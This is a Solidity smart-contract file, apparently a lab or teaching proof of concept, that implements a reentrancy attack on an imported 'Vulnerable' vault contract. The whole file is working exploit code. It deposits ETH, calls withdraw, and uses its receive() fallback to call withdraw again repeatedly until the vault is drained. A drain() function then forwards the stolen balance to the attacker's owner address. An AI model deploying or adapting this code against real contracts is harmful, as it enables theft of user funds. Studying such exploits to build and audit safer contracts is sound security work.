// SPDX-License-Identifier: MIT
import {Vulnerable} from "./Vulnerable.sol";

pragma solidity ^0.8.31;

contract VulnerableAttacker {
    Vulnerable public immutable vault;
    address public immutable owner;
    uint256 public attackAmount;
    uint256 public totalBalance;

    constructor(address _vault) {
        vault = Vulnerable(_vault);
        owner = msg.sender;
    }

    function depositValue() external payable {
        require(msg.value > 0, "Need ETH to attack");
        attackAmount = msg.value;

        vault.deposit{value: msg.value}();
    }

    function attack(uint _amount) external payable {
        require(_amount > 0, "Need ETH to attack");

        vault.withdraw(_amount);
    }

    receive() external payable {
        if (address(vault).balance >= attackAmount) {
            totalBalance += attackAmount;
            vault.withdraw(attackAmount);
        }
    }

    function drain() external {
        require(msg.sender == owner, "Not owner");
        (bool ok, ) = owner.call{value: address(this).balance}("");
        require(ok);
    }
}
